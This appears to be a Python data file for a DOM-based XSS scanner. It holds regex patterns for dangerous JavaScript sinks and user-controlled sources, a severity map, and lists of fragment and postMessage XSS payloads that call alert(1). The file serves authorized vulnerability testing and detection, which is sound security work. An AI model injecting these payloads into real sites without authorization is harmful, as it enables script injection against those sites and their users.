"""
DOM-Based XSS Payload Dataset
For authorized security testing only.
"""

# Dangerous DOM sinks — patterns to look for in JavaScript
SINKS = {
    "innerHTML": r"\.innerHTML\s*=",
    "outerHTML": r"\.outerHTML\s*=",
    "insertAdjacentHTML": r"\.insertAdjacentHTML\s*\(",
    "document_write": r"document\.write\s*\(",
    "document_writeln": r"document\.writeln\s*\(",
    "eval": r"\beval\s*\(",
    "setTimeout_string": r"setTimeout\s*\(\s*['\"]",
    "setInterval_string": r"setInterval\s*\(\s*['\"]",
    "Function_constructor": r"new\s+Function\s*\(",
    "script_src": r"\.src\s*=",
    "location_assign": r"location\s*=|location\.href\s*=|location\.assign\s*\(",
    "location_replace": r"location\.replace\s*\(",
    "window_open": r"window\.open\s*\(",
    "jquery_html": r"\$\([^)]*\)\.html\s*\(",
    "jquery_append": r"\$\([^)]*\)\.append\s*\(",
    "jquery_prepend": r"\$\([^)]*\)\.prepend\s*\(",
    "jquery_after": r"\$\([^)]*\)\.after\s*\(",
    "jquery_before": r"\$\([^)]*\)\.before\s*\(",
    "angular_bypassSecurity": r"bypassSecurityTrust",
    "react_dangerously": r"dangerouslySetInnerHTML",
}

# Tainted sources — where user input enters JavaScript
SOURCES = {
    "location_hash": r"location\.hash",
    "location_search": r"location\.search",
    "location_href": r"location\.href",
    "location_pathname": r"location\.pathname",
    "document_url": r"document\.URL",
    "document_referrer": r"document\.referrer",
    "document_cookie": r"document\.cookie",
    "window_name": r"window\.name",
    "postMessage": r"addEventListener\s*\(\s*['\"]message['\"]",
    "url_searchParams": r"URLSearchParams",
    "url_fragment": r"window\.location\.hash",
}

# DOM XSS test payloads for URL fragment injection
FRAGMENT_PAYLOADS = [
    "#<img src=x onerror=alert(1)>",
    "#<svg onload=alert(1)>",
    "#javascript:alert(1)",
    "#\"><script>alert(1)</script>",
    "#'-alert(1)-'",
    "#{{constructor.constructor('alert(1)')()}}",
]

# Payloads for postMessage-based DOM XSS
POSTMESSAGE_PAYLOADS = [
    "<img src=x onerror=alert(1)>",
    "<script>alert(1)</script>",
    "javascript:alert(1)",
    '{"type":"redirect","url":"javascript:alert(1)"}',
]

# Severity mapping based on sink type
SINK_SEVERITY = {
    "eval": "critical",
    "Function_constructor": "critical",
    "document_write": "high",
    "innerHTML": "high",
    "outerHTML": "high",
    "insertAdjacentHTML": "high",
    "location_assign": "medium",
    "location_replace": "medium",
    "jquery_html": "high",
    "angular_bypassSecurity": "critical",
    "react_dangerously": "high",
}
